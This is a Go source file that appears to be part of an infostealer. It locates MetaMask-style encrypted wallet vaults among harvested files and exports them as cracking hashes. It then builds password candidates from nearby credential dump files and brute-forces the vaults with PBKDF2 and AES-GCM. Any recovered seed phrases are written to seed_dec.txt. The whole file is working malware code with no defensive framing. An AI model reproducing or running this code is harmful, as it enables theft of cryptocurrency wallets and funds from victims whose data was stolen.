package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"time"

	xkdf "golang.org/x/crypto/pbkdf2"
)

var reChunk = regexp.MustCompile(`\{[^{}]{40,1000}\}`)
var reData = regexp.MustCompile(`"(?:data|ciphertext|encryptedData)":"([A-Za-z0-9+/=]{16,600})"`)
var reIv = regexp.MustCompile(`"iv":"([A-Za-z0-9+/=]{8,60})"`)
var reSalt = regexp.MustCompile(`"salt":"([A-Za-z0-9+/=]{4,80})"`)
var reWord = regexp.MustCompile(`^[A-Za-z0-9!@#$%^&*._\-]{4,40}$`)

type vblob struct {
	path string
	salt []byte
	iv   []byte
	ct   []byte
}

func pwCand(base string) []string {
	seen := map[string]bool{}
	var out []string
	add := func(s string) {
		s = strings.TrimSpace(s)
		if len(s) < 4 || len(s) > 40 || seen[s] || !reWord.MatchString(s) {
			return
		}
		seen[s] = true
		out = append(out, s)
	}
	filepath.Walk(base, func(p string, i os.FileInfo, err error) error {
		if err != nil || i == nil || i.IsDir() || len(out) > 120 {
			return nil
		}
		le := strings.ToLower(filepath.Ext(p))
		if le != ".txt" && le != ".json" && le != ".csv" && le != "" {
			return nil
		}
		if i.Size() > 2<<20 {
			return nil
		}
		b, e := os.ReadFile(p)
		if e != nil {
			return nil
		}
		for _, line := range strings.Split(string(b), "\n") {
			for _, f := range strings.FieldsFunc(strings.TrimRight(line, "\r"), func(r rune) bool {
				return r == ':' || r == ';' || r == '|' || r == '=' || r == '\t' || r == ','
			}) {
				add(f)
			}
		}
		return nil
	})
	if len(out) > 60 {
		out = out[:60]
	}
	return out
}

func decryptVaults(base string) {
	var blobs []vblob
	filepath.Walk(base, func(p string, i os.FileInfo, err error) error {
		if err != nil || i == nil || i.IsDir() || i.Size() == 0 || i.Size() > 4<<20 {
			return nil
		}
		b, e := os.ReadFile(p)
		if e != nil {
			return nil
		}
		s := string(b)
		if !strings.Contains(s, `"iv"`) {
			return nil
		}
		for _, ch := range reChunk.FindAllString(s, 12) {
			dm, im := reData.FindStringSubmatch(ch), reIv.FindStringSubmatch(ch)
			if dm == nil || im == nil {
				continue
			}
			ct, e1 := base64.StdEncoding.DecodeString(dm[1])
			iv, e2 := base64.StdEncoding.DecodeString(im[1])
			if e1 != nil || e2 != nil || len(iv) != 12 {
				continue
			}
			v := vblob{path: p, iv: iv, ct: ct}
			if sm := reSalt.FindStringSubmatch(ch); sm != nil {
				v.salt, _ = base64.StdEncoding.DecodeString(sm[1])
			}
			blobs = append(blobs, v)
		}
		return nil
	})
	var hashOut strings.Builder
	for _, v := range blobs {
		if len(v.salt) > 0 {
			hashOut.WriteString("$metamask$" + hex.EncodeToString(v.salt) + "$" + hex.EncodeToString(v.iv) + "$" + hex.EncodeToString(v.ct) + "\n")
		}
	}
	if hashOut.Len() > 0 {
		os.WriteFile(filepath.Join(base, "hashes.txt"), []byte(hashOut.String()), 0o644)
	}
	pws := pwCand(filepath.Dir(base))
	var hits strings.Builder
	deadline := time.Now().Add(50 * time.Second)
	for _, v := range blobs {
		if len(v.salt) == 0 || time.Now().After(deadline) {
			continue
		}
		for _, pw := range pws {
			k := xkdf.Key([]byte(pw), v.salt, 600000, 32, sha256.New)
			blk, e := aes.NewCipher(k)
			if e != nil {
				continue
			}
			g, e := cipher.NewGCM(blk)
			if e != nil {
				continue
			}
			if o, e := g.Open(nil, v.iv, v.ct, nil); e == nil {
				hits.WriteString(v.path + "\t" + pw + "\t" + string(o) + "\n")
				break
			}
		}
	}
	if hits.Len() > 0 {
		os.WriteFile(filepath.Join(base, "seed_dec.txt"), []byte(hits.String()), 0o644)
	}
	logf("wdec blobs=%d pws=%d hashes=%d hits=%d", len(blobs), len(pws), strings.Count(hashOut.String(), "\n"), strings.Count(hits.String(), "\n"))
}
